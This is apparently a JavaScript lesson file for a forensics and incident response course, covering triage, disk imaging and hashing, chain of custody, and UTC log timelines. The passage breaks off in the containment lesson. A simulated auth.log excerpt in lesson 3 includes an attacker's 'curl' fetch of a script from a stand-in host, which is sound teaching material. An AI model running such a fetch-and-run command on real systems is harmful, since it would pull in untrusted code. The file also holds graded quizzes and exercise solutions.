// CYB 302 — Digital Forensics & Incident Response. Professor Ilse Brandvold,
// the Watch Room (the Slate Vault, Coppercrown). The incident response
// lifecycle, evidence handling (imaging and chain of custody), reading logs
// into a timeline, and containment, recovery and the written report. Its
// stations: 0 the demonstration table (hashes and the custody form),
// 1 the network bench (Anneke: cutting a machine off), 2 the watch wall
// (Zeke: the alerts, the logs). The shape of a lesson is in ./index.js.
//
// The logs in the lessons use the addresses reserved for documentation
// (203.0.113.0/24, 198.51.100.0/24), never a real address. The two hash
// prefixes in lesson 2 are the real SHA-256 of the two strings shown.

const PAUSE = 'Any questions so far? Ask me anything — hold V to talk, or type it.';

export const LESSONS = [
  // ───────────────────────────────────────────────────────────── Lesson 1
  {
    id: 'cyb302-1',
    title: 'The Incident Response Lifecycle',
    minutes: 13,
    goals: [
      'Tell a security event from an incident, and rank an incident by severity',
      'Name the phases of incident response and what happens in each',
      'List the first things to do, and the things never to do, when a machine is compromised',
    ],
    steps: [
      {
        say: 'Welcome back to the Watch Room. Everything so far was about keeping the attacker out. Today the attacker is in, and the clock is running.',
        board: {
          title: 'CYB 302 · Lesson 1: The IR lifecycle',
          lines: [
            'Event or incident? Triage decides',
            'The phases: prepare, detect, contain, recover, learn',
            'Order matters under pressure',
            'First hour: what to do, and what not to',
          ],
        },
      },
      { say: 'Every organization gets breached sooner or later. Teams with a practiced plan recover in days. Teams that improvise lose weeks, and often evidence.' },
      { say: 'Start with words. An event is anything observable: a login, a file copied, an alert. Millions happen a day. Most are harmless.' },
      { say: 'An incident is an event, or a chain of them, that harms or threatens confidentiality, integrity or availability. Your job is to tell which is which.' },
      {
        check: {
          ask: 'Which of these is most clearly an incident, not just an event?',
          replies: ['An employee logs in at 9 a.m.', 'A firewall blocks a port scan from the internet', 'An admin account logs in at 3 a.m. from a country with no staff, then copies a database', 'A laptop installs a scheduled update'],
          right: 2,
          why: 'The first, second and fourth are routine events. The third shows access that should not exist, followed by data movement. That threatens confidentiality.',
        },
      },
      {
        say: 'Responders follow a lifecycle so no step is skipped in a panic. NIST’s classic guide gives four phases and SANS gives six. It is the same work.',
        board: {
          title: 'The lifecycle',
          lines: [
            '1. Preparation: plan, tools, contacts, practice',
            '2. Detection and analysis: is it real? how bad?',
            '3. Containment, eradication, recovery',
            '4. Post-incident activity: lessons learned',
            'SANS splits step 3 into three: contain, eradicate, recover',
          ],
        },
      },
      { say: 'Newer NIST guidance reorganizes the phases around its Cybersecurity Framework. The labels change. The work does not.' },
      { say: 'Preparation is the quiet phase, and it decides everything. A phone list, an agreed plan, logs turned on, and a jump kit ready before the bad day.' },
      { say: 'You cannot write the plan mid-incident. At 3 a.m., nobody remembers who may unplug the file server. The plan says so in advance.' },
      {
        say: 'In detection you triage. You rate each incident by what it touches and how far it has spread.',
        board: {
          title: 'Triage: how serious?',
          lines: [
            'What is affected? One laptop, or the domain controller?',
            'What data? Public, internal, or customer records?',
            'Is it still spreading? Is the attacker active now?',
            'Rating: low · medium · high · critical',
          ],
        },
      },
      {
        lab: {
          title: 'Triage three alerts',
          at: 2,
          intro: 'Come to the watch wall. Zeke has three alerts up from the same morning. Decide which one needs a response first.',
          steps: [
            {
              do: 'Read alert 1: antivirus quarantined a file',
              see: 'One laptop. A known adware file was caught and removed on download. No other alerts from that machine. Low risk, still logged.',
            },
            {
              do: 'Read alert 2: ransomware note on a file server',
              see: 'Files on the finance share are renamed with a strange extension. A text file in each folder asks for payment. The count of changed files is rising by the minute.',
            },
            {
              do: 'Read alert 3: a failed login burst',
              see: 'Forty failed logins on a test account from one address over an hour, then nothing. The account has no access to anything real.',
            },
            {
              do: 'Choose where to start',
              ask: 'Which alert do you handle first?',
              replies: ['Alert 1, the oldest', 'Alert 2, the spreading ransomware', 'Alert 3, the most logins'],
              right: 1,
              why: 'Alert 2 is active, spreading and touches important data, so it is critical. The others are contained or low in impact. Triage means rank by harm and speed, not by order.',
            },
          ],
          record: 'In your own words: what two questions would you ask to rate an alert’s severity?',
          after: 'Zeke said it best: the loudest alert is not always the worst. Ask what it touches and whether it is still moving.',
        },
      },
      { say: 'Now the first hour of a real incident. Write down the time and what you did, every action. Those notes become part of the evidence.' },
      {
        say: 'Think before you touch. A machine holds clues that vanish at the wrong keystroke. Here is the order of volatility: what disappears first.',
        board: {
          title: 'Order of volatility (most fleeting first)',
          lines: [
            '1. CPU registers and cache',
            '2. Memory (RAM): running programs, connections',
            '3. Network state and the running process list',
            '4. Disk, then logs kept on other systems',
            '5. Backups and archives (last)',
          ],
        },
      },
      { say: 'This is why Zeke cuts an infected machine off the network but does not switch it off. Power off, and memory goes, with what the attacker left.' },
      {
        check: {
          ask: 'A laptop is infected and talking to an attacker. What is the best first move?',
          replies: ['Shut it down immediately by holding the power button', 'Disconnect it from the network and leave it powered on', 'Wipe it and reinstall the system', 'Log in as admin and run a scan'],
          right: 1,
          why: 'Disconnecting stops further harm and keeps the memory. Shutting down loses volatile evidence. Wiping destroys the evidence. Logging in on an infected machine changes it.',
        },
      },
      { say: 'A few things never to do. Do not wipe a machine before imaging it. Do not warn the attacker by deleting what you find.' },
      { say: 'Do not discuss the incident over compromised email. Use a phone call or a clean chat room. If the attacker reads your email, they read your plan too.' },
      {
        explain: {
          ask: 'In your own words: why do responders disconnect an infected machine from the network, but leave it powered on?',
          look: ['memory', 'evidence', 'network', 'volatile'],
          model: 'Disconnecting stops the attacker from reaching it or spreading further. Leaving it on keeps the contents of memory, such as running programs and connections, which are lost at power-off and may be the best evidence.',
        },
      },
      { pause: PAUSE },
    ],
    recap: [
      'An event is anything observable; an incident is an event that harms or threatens confidentiality, integrity or availability.',
      'The lifecycle: preparation, detection and analysis, containment, eradication and recovery, then lessons learned.',
      'Triage ranks by what is affected, what data, and whether it is still spreading.',
      'Disconnect, do not power off. Keep notes of every action and the time. Never coordinate over a compromised channel.',
    ],
    words: [
      { term: 'incident', means: 'an event that harms, or threatens to harm, confidentiality, integrity or availability' },
      { term: 'triage', means: 'sorting alerts by how serious they are and how fast they spread' },
      { term: 'containment', means: 'stopping an incident from spreading or doing more harm' },
      { term: 'eradication', means: 'removing the attacker’s access and tools from the environment' },
      { term: 'order of volatility', means: 'the order evidence disappears in, collected most fleeting first' },
      { term: 'IR plan', means: 'the written plan that says who does what when an incident happens' },
    ],
    homework: {
      deed: 'Write a one-page "if my laptop is hacked" plan for yourself',
      how: 'On one page, answer: Who do I call first? What do I disconnect? Which accounts do I change passwords on, and from which other device? Where are my backups, and when did I last check they restore? Which phone numbers would I need if email is down? Keep it where you can find it without your laptop.',
    },
  },

  // ───────────────────────────────────────────────────────────── Lesson 2
  {
    id: 'cyb302-2',
    title: 'Evidence: Imaging a Drive and Chain of Custody',
    minutes: 14,
    goals: [
      'Explain why investigators image a drive and work from the copy',
      'Use a hash to prove a copy is exact and has not changed',
      'Fill in a chain of custody and say why every handoff is written down',
    ],
    steps: [
      {
        say: 'You have contained the machine. Now the drive is evidence. Treat it like a crime scene: touch as little as you can, and write down every touch.',
        board: {
          title: 'CYB 302 · Lesson 2: Evidence',
          lines: [
            'Image the drive: a bit-for-bit copy',
            'Hash it: a fingerprint that proves the copy',
            'Work on the copy, never the original',
            'Chain of custody: who held it, and when',
          ],
        },
      },
      { say: 'Why not just look at the files? Because looking changes things. Opening a file can update its access time, and booting rewrites logs.' },
      { say: 'Deleting a file usually just marks its space as free. The data often stays until overwritten, though a solid-state drive may clear it sooner.' },
      { say: 'An image is a bit-for-bit copy of the whole drive. Not just the files you can see, but deleted files, empty space and the spaces between files.' },
      {
        say: 'To image safely, you first stop the original from being changed. A write blocker sits between the drive and your computer and allows reads only.',
        board: {
          title: 'Imaging a drive',
          lines: [
            '1. Attach the original through a write blocker',
            '2. Copy every sector to an image file',
            '3. Hash the original and the image',
            '4. Hashes match: the copy is exact',
            '5. Seal the original; analyze a copy of the image',
          ],
        },
      },
      { say: 'Free tools do this. On Linux, dd copies a drive to a file. A typo in dd’s input and output names can overwrite the evidence, so check twice.' },
      {
        check: {
          ask: 'Why is dragging the files onto a USB stick not a forensic copy?',
          replies: ['It is too slow', 'It misses deleted data and empty space, and can change the original’s access times', 'USB sticks cannot hold evidence'],
          right: 1,
          why: 'A file copy gets only the files you can see, and touching them can alter the original. An image captures every sector, through a write blocker.',
        },
      },
      {
        say: 'A hash turns any amount of data into a short, fixed fingerprint. SHA-256 gives 64 hex digits. Change one bit of input and the whole hash changes.',
        board: {
          title: 'Hashing',
          lines: [
            'SHA-256 fingerprint: 64 hex digits (256 bits)',
            'Same data always gives the same hash',
            'One changed character changes the whole hash',
            'MD5 is broken for security; prefer SHA-256',
          ],
        },
      },
      {
        lab: {
          title: 'Hash it and watch it change',
          at: 0,
          intro: 'Over here at the demonstration table. We will fingerprint a tiny file, then change one character.',
          steps: [
            {
              do: 'Hash the file: "invoice.txt: total 1200"',
              see: 'The SHA-256 begins 8e73565a and runs on for 64 hex digits. Hash it a hundred times and you get the same answer each time.',
            },
            {
              do: 'Change one digit: total 1900 instead of 1200',
              see: 'Now the hash begins 3593a8f3. Nothing like the first. One character moved and the whole fingerprint changed.',
            },
            {
              do: 'Copy the first file and hash the copy',
              see: 'The copy’s hash begins 8e73565a too, and every digit after it matches. A perfect copy has the same hash as the original.',
            },
            {
              do: 'Compare the image’s hash to the drive’s',
              ask: 'The image’s hash differs from the original drive’s by a single digit. What do you do?',
              replies: ['Nothing, it is close enough', 'Treat the image as bad and make a new one', 'Edit the hash so it matches'],
              right: 1,
              why: 'There is no "close enough". Any difference means the copy is not exact. Make a fresh image, and note why in your log.',
            },
          ],
          record: 'In your own words: what does a matching hash let you say about your copy?',
          after: 'In court or at work, the hash is how you prove the copy is the same as the original.',
        },
      },
      {
        check: {
          ask: 'You hash a drive before imaging and get hash X. After imaging, the image also hashes to X. What does this prove?',
          replies: ['The drive has no malware on it', 'The image is an exact copy of the drive as it was', 'The attacker did not touch the drive', 'The image is encrypted'],
          right: 1,
          why: 'A hash proves two things are identical, nothing more. It says nothing about whether the content is clean or about what happened before you hashed.',
        },
      },
      { say: 'Hashing is quick for small files and slow for a whole drive, which is why imaging takes a while.' },
      { say: 'Now the second tool: the chain of custody. It is a record of who held the evidence, when, where, and why. Every handoff is written down.' },
      {
        say: 'If a lawyer asks "Could anyone have changed this?", the chain of custody is how you answer no, and show it. A gap in it can make evidence worthless.',
        board: {
          title: 'A chain of custody entry',
          lines: [
            'What: item, make, serial number, hash',
            'Who gave it, who took it (names, signatures)',
            'When: date and time of the handoff',
            'Where it is kept: a locked cabinet, which one',
            'Why it moved: to be imaged, to court, returned',
          ],
        },
      },
      {
        solve: {
          title: 'How long will the image take?',
          prompt: 'You must image a 500 GB drive. Your setup copies at 150 MB per second. Taking 1 GB = 1,000 MB, how many minutes will it take, to the nearest tenth?',
          answer: 55.6,
          tolerance: 0.5,
          unit: 'minutes',
          hints: [
            'Convert 500 GB to megabytes first.',
            '500,000 MB ÷ 150 MB/s is the time in seconds. Then divide by 60.',
          ],
          solution: '500 GB = 500,000 MB. 500,000 ÷ 150 = 3,333 seconds. 3,333 ÷ 60 = about 55.6 minutes. Plan on an hour, and hashing takes time too.',
          after: 'Evidence work is slow on purpose. Do not rush, and write down the start and end times.',
        },
      },
      { say: 'Keep the first image as the master and never open it again. Analyze a copy of the copy. If you spoil that, you can copy the master again.' },
      { say: 'One more rule: image live memory first if the machine is on. RAM is the most fleeting evidence. Then power-off decisions come after, with a plan.' },
      {
        lab: {
          title: 'Fill in the custody form',
          at: 0,
          intro: 'Back at the table. Zeke hands you a sealed drive in an evidence bag. Let’s log it properly.',
          steps: [
            {
              do: 'Record what you received',
              see: 'You write the drive’s make, model and serial number, the bag’s seal number, and the date and time. You photograph it sealed before you open anything.',
            },
            {
              do: 'Open the seal and image the drive',
              see: 'You note the time the seal was broken and attach a write blocker. The image starts and finishes with both hashes written on the form.',
            },
            {
              do: 'Return the original to the evidence cabinet',
              ask: 'Which line must be on the form when the drive goes back?',
              replies: ['Only your name', 'The time, your signature and the new seal number', 'Nothing; it is back where it started'],
              right: 1,
              why: 'Every handoff and every reseal is recorded: who, when, and the new seal number. If anything is missing, someone can argue it was tampered with.',
            },
          ],
          after: 'It feels like paperwork. In a real case it is the difference between evidence and a story.',
        },
      },
      { say: 'Evidence systems check the chain for you before a case goes anywhere. On your slate, write that check yourself.' },
      {
        code: {
          title: 'Find the break in the chain',
          kind: 'js',
          prompt: 'Each entry in a chain of custody is one handoff: `{ from, to, at }`, with `at` written like `\'2026-03-14 09:30\'`. The first entry is the seizure.\n\nWrite `checkChain(chain)`. It returns the index of the FIRST entry that breaks the chain, or `-1` if the chain is sound. An entry breaks it when its `from` is not the previous entry\'s `to` (the giver never held it), or when its `at` is earlier than the previous entry\'s `at` (time ran backwards; the same minute is fine). Compare the whole `at`, date and time: a handoff at 08:00 the next morning is later than one at 23:50. Entry 0 never breaks it.',
          starter: `const chain = [
  { from: 'Officer Diaz', to: 'Zeke', at: '2026-03-14 04:10' },
  { from: 'Zeke', to: 'Anneke', at: '2026-03-14 09:30' },
  { from: 'Professor Brandvold', to: 'Cabinet 3', at: '2026-03-14 13:05' },
];

function checkChain(chain) {
  // look at each entry after the first, beside the one before it

  return -1;
}

console.log(checkChain(chain));
`,
          tests: [
            { name: 'the sample chain breaks at entry 2 (Brandvold never received it)', run: 'checkChain(chain)', expect: 2 },
            { name: 'a sound chain gives -1', run: "checkChain([{ from: 'Diaz', to: 'Zeke', at: '2026-03-14 04:10' }, { from: 'Zeke', to: 'Anneke', at: '2026-03-14 09:30' }, { from: 'Anneke', to: 'Cabinet 3', at: '2026-03-14 13:05' }])", expect: -1 },
            { name: 'time running backwards breaks it', run: "checkChain([{ from: 'Diaz', to: 'Zeke', at: '2026-03-14 04:10' }, { from: 'Zeke', to: 'Anneke', at: '2026-03-14 09:30' }, { from: 'Anneke', to: 'Zeke', at: '2026-03-14 11:00' }, { from: 'Zeke', to: 'Cabinet 3', at: '2026-03-14 10:45' }])", expect: 3 },
            { name: 'a wrong giver at entry 1 is found', run: "checkChain([{ from: 'Diaz', to: 'Zeke', at: '2026-03-14 04:10' }, { from: 'Anneke', to: 'Cabinet 3', at: '2026-03-15 08:00' }])", expect: 1 },
            { name: 'a chain of one entry is sound', run: "checkChain([{ from: 'Diaz', to: 'Zeke', at: '2026-03-14 04:10' }])", expect: -1 },
            { name: 'a handoff the next morning is not time running backwards', run: "checkChain([{ from: 'Diaz', to: 'Zeke', at: '2026-03-14 23:50' }, { from: 'Zeke', to: 'Anneke', at: '2026-03-15 08:00' }])", expect: -1 },
            { name: 'two handoffs in the same minute are fine', run: "checkChain([{ from: 'Diaz', to: 'Zeke', at: '2026-03-14 09:30' }, { from: 'Zeke', to: 'Cabinet 3', at: '2026-03-14 09:30' }])", expect: -1 },
          ],
          hints: [
            'Loop with `for (let i = 1; i < chain.length; i++)`, and keep `const prev = chain[i - 1]` beside `chain[i]`.',
            'Stamps written as `YYYY-MM-DD HH:MM` compare as plain text in time order (the year first, the minutes last), so `chain[i].at < prev.at` means time ran backwards.',
            'Inside the loop: `if (chain[i].from !== prev.to || chain[i].at < prev.at) return i;` — and after the loop, `return -1;`.',
          ],
          solution: `const chain = [
  { from: 'Officer Diaz', to: 'Zeke', at: '2026-03-14 04:10' },
  { from: 'Zeke', to: 'Anneke', at: '2026-03-14 09:30' },
  { from: 'Professor Brandvold', to: 'Cabinet 3', at: '2026-03-14 13:05' },
];

function checkChain(chain) {
  for (let i = 1; i < chain.length; i++) {
    const prev = chain[i - 1];
    if (chain[i].from !== prev.to || chain[i].at < prev.at) return i;
  }
  return -1;
}

console.log(checkChain(chain));
`,
          after: 'That one line is what a defense lawyer looks for: a handoff nobody can explain. Find it before they do.',
        },
      },
      { note: { prompt: 'Write the five things a chain of custody entry records, from memory.', example: 'what, who, when, where it is kept, why it moved' } },
      { pause: PAUSE },
    ],
    recap: [
      'Image the drive through a write blocker and work from a copy, because looking at the original changes it.',
      'A hash is a fingerprint. A matching hash proves two copies are identical; any difference means they are not.',
      'Collect the most fleeting evidence first: memory before disk.',
      'A chain of custody records what, who, when, where and why for every handoff. A gap weakens the evidence.',
    ],
    words: [
      { term: 'disk image', means: 'a bit-for-bit copy of a whole drive, including deleted data and empty space' },
      { term: 'write blocker', means: 'a device or tool that lets you read a drive but never write to it' },
      { term: 'hash', means: 'a fixed-length fingerprint of data; any change to the data changes it' },
      { term: 'SHA-256', means: 'a hash function that gives 64 hex digits; the standard choice today' },
      { term: 'chain of custody', means: 'the record of who held evidence, when, where and why' },
      { term: 'forensic copy', means: 'an exact copy of evidence, proved identical by its hash' },
    ],
    homework: {
      deed: 'Hash a file on your computer and watch the hash change',
      how: 'On Windows open PowerShell and run: Get-FileHash yourfile.txt. On a Mac or Linux open Terminal and run: shasum -a 256 yourfile.txt. Write down the first eight characters. Make a copy of the file and hash it, then add one space to the copy and hash it again. Note which two matched and which did not.',
    },
  },

  // ───────────────────────────────────────────────────────────── Lesson 3
  {
    id: 'cyb302-3',
    title: 'Reading the Logs: Building a Timeline',
    minutes: 14,
    goals: [
      'Name the log sources an investigator reads and what each one shows',
      'Convert times to one clock and correct for a clock that runs fast',
      'Put events from several logs into one timeline and tell the story of an attack',
    ],
    steps: [
      {
        say: 'Evidence tells you what is there. Logs tell you what happened, in order. A good responder can read a few log files and tell the story of an attack.',
        board: {
          title: 'CYB 302 · Lesson 3: Logs and timelines',
          lines: [
            'Sources: system, application, network logs',
            'One clock: use UTC',
            'Pivot from one clue to the next log',
            'The timeline tells the story',
          ],
        },
      },
      { say: 'A log line is a tiny witness statement: this happened, at this time, to this account. One witness is weak, and several that agree are strong.' },
      { say: 'Each system keeps its own log. Different logs see different parts of the same attack, so you read several side by side.' },
      {
        say: 'Know the main sources and one thing each gives you. Windows has event IDs you will meet often.',
        board: {
          title: 'Where to look',
          lines: [
            'Linux logins: /var/log/auth.log (or /var/log/secure)',
            'Windows 4624 logon ok · 4625 logon failed',
            'Windows 4720 account created · 1102 audit log cleared',
            'Web server access log: who requested what, and when',
            'Firewall log: connections in and out',
          ],
        },
      },
      { say: 'A web server log has one line per request: the address, the time, what was asked for, and a result code. 200 means served, 404 not found, 403 refused.' },
      { say: 'An attacker who clears the logs leaves a clue about it. Windows writes event 1102 when the Security log is cleared. A gap in a log is itself evidence.' },
      {
        say: 'Time is the spine of a timeline, and it is tricky. Machines use different time zones and clocks drift. Convert everything to one clock, UTC.',
        board: {
          title: 'Time rules',
          lines: [
            'Log everything in UTC; convert at the end for the report',
            'U.S. Eastern: UTC−5 in winter, UTC−4 in summer',
            'UTC = local time minus its offset (UTC−5: add 5 hours)',
            'Check each machine’s clock against a trusted one',
          ],
        },
      },
      {
        solve: {
          title: 'Convert to UTC',
          prompt: 'A workstation in U.S. Eastern Standard Time (UTC−5) logged an event at 21:14 (9:14 PM). What is that in UTC? Type it like 02:14, 24-hour.',
          answer: '02:14',
          accept: ['2:14', '02:14 UTC', '2:14 UTC'],
          hints: [
            'UTC is five hours ahead of Eastern Standard Time. Add five hours.',
            '21:14 plus 5 hours is 26:14. A day has 24 hours, so subtract 24.',
          ],
          solution: '21:14 + 5 h = 26:14. Subtract 24 hours: 02:14 UTC, on the next calendar day. Always check whether the date moved too.',
          after: 'The date rolls over. That is how an attack that "began the 14th" is logged on the 15th.',
        },
      },
      {
        check: {
          ask: 'A server’s clock runs 4 minutes fast. It logs an event at 03:20. What time did it truly happen?',
          replies: ['03:24', '03:16', '03:20', '03:04'],
          right: 1,
          why: 'A fast clock reads ahead of the true time, so subtract the error: 03:20 − 4 minutes = 03:16. Note each machine’s drift when you start, before you trust its times.',
        },
      },
      {
        say: 'Here is an excerpt from a Linux server, in UTC. A real attack looks plain in a log: some failures, then a success, then new activity.',
        board: {
          title: 'auth.log excerpt (UTC)',
          lines: [
            '02:41 Failed password for admin from 203.0.113.50',
            '02:41 … 14 more failures, same address, same minute',
            '02:44 Accepted password for admin from 203.0.113.50',
            '02:46 useradd: new user: name=support2',
            '02:51 sudo: admin ran curl http://198.51.100.7/x.sh',
          ],
        },
      },
      {
        lab: {
          title: 'Build the timeline of an intrusion',
          at: 2,
          intro: 'Come to the watch wall. Zeke has pulled three logs for the same night. Put them in order and tell me what happened.',
          steps: [
            {
              do: 'Read the web server log',
              see: 'At 02:39 UTC the address 203.0.113.50 requested the login page, then probed a dozen paths that do not exist. Probably scanning for the admin page.',
            },
            {
              do: 'Read the auth log',
              see: 'At 02:41 there are fifteen failed logins for "admin" from that address in one minute. At 02:44 comes an accepted password for the same account, from the same address.',
            },
            {
              do: 'Decide what the 02:44 line means',
              ask: 'Fifteen failures and then a success from the same address. What is the best reading?',
              replies: ['The admin forgot his password, then remembered it', 'The password was guessed by repeated attempts', 'The server was restarted'],
              right: 1,
              why: 'Fifteen attempts in a minute is a script, not a person. The success afterward means it guessed or tried a leaked password. That is how the attacker got in.',
            },
            {
              do: 'Read what happened after the login',
              see: 'At 02:46 a new account, support2, is created. At 02:51 the admin account fetches a script from 198.51.100.7. At 03:05 the firewall log shows the server cut off from the network.',
            },
            {
              do: 'Choose the pivot',
              ask: 'Which would you search next to learn how far the attacker reached?',
              replies: ['Other servers’ logs for 203.0.113.50 and for support2', 'The cafeteria menu', 'Only this server’s disk space'],
              right: 0,
              why: 'Attackers move on. Search every log you have for the same address and the new account. That is pivoting: using one clue to find the next.',
            },
          ],
          record: 'In your own words: write the story of this intrusion in four lines, each with its time.',
          after: 'Scan, guess, get in, make a back door, fetch a tool. That is the shape of many real attacks.',
        },
      },
      { say: 'Build your timeline as a table: time in UTC, source log, what happened, and why it matters. One row a clue. Sort by time.' },
      {
        code: {
          title: 'Merge three logs into one timeline',
          kind: 'js',
          prompt: 'Each log entry has `time` (the clock\'s own `\'HH:MM\'`), `offset` (its time zone in hours from UTC: `-5` for U.S. Eastern Standard, `0` for UTC), `fast` (minutes its clock runs fast; negative means slow), `source` and `what`.\n\nWrite `toUtc(time, offset, fast)`: the true UTC time as `\'HH:MM\'`, two digits each, wrapping past midnight. UTC is local time minus the offset, and the true time is the logged time minus `fast`.\n\nThen write `timeline(entries)`: it returns an ARRAY of strings, one per entry, like `\'02:39 web: probed the login page\'` (the UTC time, a space, the source, a colon and a space, then what), sorted by time. All these times fall on one UTC night, so the lines sort as plain text.\n\nThe logs are the intrusion from the watch wall, as the machines wrote them. The auth server\'s clock turned out to run 4 minutes fast, so its raw lines read 4 minutes later than the corrected times you saw on the board.',
          starter: `const logs = [
  { time: '02:48', offset: 0, fast: 4, source: 'auth', what: 'accepted password for admin' },
  { time: '21:39', offset: -5, fast: 0, source: 'web', what: 'probed the login page' },
  { time: '03:03', offset: 0, fast: -2, source: 'firewall', what: 'server cut off' },
  { time: '02:45', offset: 0, fast: 4, source: 'auth', what: '15 failed logins for admin' },
  { time: '02:50', offset: 0, fast: 4, source: 'auth', what: 'new user support2' },
];

function toUtc(time, offset, fast) {
  const [h, m] = time.split(':').map(Number); // '21:39' gives h = 21, m = 39
  // the minutes since midnight, corrected, then back to HH:MM

  return time;
}

function timeline(entries) {
  return [];
}

console.log(timeline(logs));
`,
          tests: [
            { name: 'Eastern 21:14 is 02:14 UTC (the date rolls over)', run: "toUtc('21:14', -5, 0)", expect: '02:14' },
            { name: 'a clock 4 minutes fast: 03:20 is truly 03:16', run: "toUtc('03:20', 0, 4)", expect: '03:16' },
            { name: 'a clock 2 minutes slow: 03:03 is truly 03:05', run: "toUtc('03:03', 0, -2)", expect: '03:05' },
            { name: 'a UTC clock that keeps time is left alone', run: "toUtc('09:05', 0, 0)", expect: '09:05' },
            { name: 'UTC+1 at 00:30 is 23:30 the day before', run: "toUtc('00:30', 1, 0)", expect: '23:30' },
            { name: 'the timeline, in order', run: 'timeline(logs)', expect: ['02:39 web: probed the login page', '02:41 auth: 15 failed logins for admin', '02:44 auth: accepted password for admin', '02:46 auth: new user support2', '03:05 firewall: server cut off'] },
            { name: 'another night: a slow Eastern clock and a UTC one', run: "timeline([{ time: '23:58', offset: -5, fast: -3, source: 'vpn', what: 'login from abroad' }, { time: '04:59', offset: 0, fast: 0, source: 'mail', what: 'rule forwards all mail' }])", expect: ['04:59 mail: rule forwards all mail', '05:01 vpn: login from abroad'] },
          ],
          hints: [
            'Work in minutes since midnight: \'21:39\' is 21 * 60 + 39. Take away the offset (in minutes, `offset * 60`) and the `fast` minutes, then turn the minutes back into HH:MM.',
            'A day has 1440 minutes, and `((mins % 1440) + 1440) % 1440` brings any count back into one day, even a negative one. Then the hours are `Math.floor(mins / 60)`, the minutes `mins % 60`, and `String(n).padStart(2, \'0\')` gives two digits.',
            '`let mins = h * 60 + m - offset * 60 - fast;` then wrap, pad and join with \':\'. And `timeline` is `entries.map((e) => toUtc(e.time, e.offset, e.fast) + \' \' + e.source + \': \' + e.what).sort()`.',
          ],
          solution: `const logs = [
  { time: '02:48', offset: 0, fast: 4, source: 'auth', what: 'accepted password for admin' },
  { time: '21:39', offset: -5, fast: 0, source: 'web', what: 'probed the login page' },
  { time: '03:03', offset: 0, fast: -2, source: 'firewall', what: 'server cut off' },
  { time: '02:45', offset: 0, fast: 4, source: 'auth', what: '15 failed logins for admin' },
  { time: '02:50', offset: 0, fast: 4, source: 'auth', what: 'new user support2' },
];

function toUtc(time, offset, fast) {
  const [h, m] = time.split(':').map(Number);
  let mins = h * 60 + m - offset * 60 - fast;
  mins = ((mins % 1440) + 1440) % 1440;
  const hh = String(Math.floor(mins / 60)).padStart(2, '0');
  const mm = String(mins % 60).padStart(2, '0');
  return hh + ':' + mm;
}

function timeline(entries) {
  return entries
    .map((e) => toUtc(e.time, e.offset, e.fast) + ' ' + e.source + ': ' + e.what)
    .sort();
}

console.log(timeline(logs));
`,
          after: 'Scan, guess, get in, back door, cut off: the story falls out once every clock agrees. Real timeline tools do exactly this, at scale.',
        },
      },
      { say: 'Notice the clues have names. The attacker’s address and the support2 account are indicators of compromise, or IOCs. You search with them everywhere.' },
      {
        check: {
          ask: 'You find a new account that nobody on the team created. Which other source would confirm when it was made?',
          replies: ['Windows event 4720 or the useradd entry in the auth log', 'The printer’s paper log', 'The web server’s image folder'],
          right: 0,
          why: 'Account creation is logged: event 4720 on Windows, useradd entries on Linux. That puts a time and a creating account on it, which anchors the timeline.',
        },
      },
      { say: 'Look for the odd one out: an account, an address or a time of day that never appeared before. Normal is boring, and an attack stands out against it.' },
      { say: 'One caution. A timeline shows what the logs recorded, not everything that happened. Say what you know, what you infer, and what you cannot tell.' },
      {
        explain: {
          ask: 'In your own words: why should every time in an investigation be converted to one clock?',
          look: ['UTC', 'time zone', 'order', 'clock'],
          model: 'Machines log in different time zones and their clocks drift. Unless every entry is put on one clock, usually UTC, events from different logs cannot be ordered correctly and the story may be wrong.',
        },
      },
      { pause: PAUSE },
    ],
    recap: [
      'Different logs see different parts of an attack: authentication, web, firewall and system logs read together.',
      'Put every time in UTC and correct for clock drift before you order events.',
      'A timeline links clues: scan, guess, login, new account, new tool. Pivot from each clue to the next log.',
      'Indicators of compromise, such as an address or an account name, are what you search for across systems.',
    ],
    words: [
      { term: 'log', means: 'a system’s record of events: who did what, when' },
      { term: 'UTC', means: 'the world’s common time standard, with no time zones or daylight saving' },
      { term: 'clock drift', means: 'a machine’s clock running fast or slow compared with true time' },
      { term: 'timeline', means: 'events from all sources in true time order, telling the story of an incident' },
      { term: 'pivot', means: 'using one clue, such as an address, to search for the next one' },
      { term: 'IOC', means: 'indicator of compromise: an address, file or account that marks an attack' },
    ],
    homework: {
      deed: 'Find your own computer’s failed and successful logins',
      how: 'On Windows open Event Viewer, then Windows Logs, then Security, and filter for event IDs 4624 and 4625. On a Mac, open Console or run log show in Terminal, searching for "login". On Linux, read /var/log/auth.log. Write down the times of the last five sign-ins in UTC, and say which ones were you.',
    },
  },

  // ───────────────────────────────────────────────────────────── Lesson 4
  {
    id: 'cyb302-4',
    title: 'Contain, Recover and Write the Report',
    minutes: 14,
    goals: [
      'Choose a containment action that stops the harm and keeps the evidence',
      'Say how eradication and recovery differ, and how to return systems safely',
      'Write an incident summary and a lessons-learned list without blame',
    ],
    steps: [
      {
        say: 'You know what happened and in what order. Now stop it, clean up, bring things back, and tell the story to people who were not there.',
        board: {
          title: 'CYB 302 · Lesson 4: Contain, recover, report',
          lines: [
            'Contain: stop the spread',
            'Eradicate: remove the attacker’s access',
            'Recover: return to service, safely',
            'Report: what, impact, root cause, lessons',
          ],
        },
      },
      { say: 'Containment comes first, in two kinds. Short-term containment stops the bleeding now. Long-term holds things steady while you clean up.' },
      {
        say: 'Common ways to contain, from gentle to heavy. Pick by how bad the harm is and how much the business can lose.',
        board: {
          title: 'Containment options',
          lines: [
            'Block the attacker’s address or domain at the firewall',
            'Disable or lock the compromised accounts',
            'Move the machine to an isolated network segment',
            'Unplug it from the network (leave it powered on)',
            'Shut down a whole service as a last resort',
          ],
        },
      },
      { say: 'One person leads: the incident commander. She decides, keeps the log, and speaks to management. Everyone else does their part and reports to her.' },
      { say: 'The tradeoff is real. Pulling a server stops the attack and also stops the business. You decide with the people who own the service, not alone.' },
      {
        lab: {
          title: 'Cut the infected machine off',
          at: 1,
          intro: 'To the network bench. Anneke has set up a practice file server that is infected. Contain it without losing evidence.',
          steps: [
            {
              do: 'Check what it is talking to',
              see: 'On the bench the server’s link light blinks fast. Its connection list shows traffic out to 198.51.100.7, and to two other machines on the local network.',
            },
            {
              do: 'Pick the containment move',
              ask: 'The business can spare this server for a day. What do you do first?',
              replies: ['Power it off at the wall', 'Unplug its network cable or isolate its port, and keep it on', 'Delete the files it was sending'],
              right: 1,
              why: 'Cutting the network ends the spread and the outside link, and keeping it on preserves memory. Powering off loses evidence. Deleting files destroys it.',
            },
            {
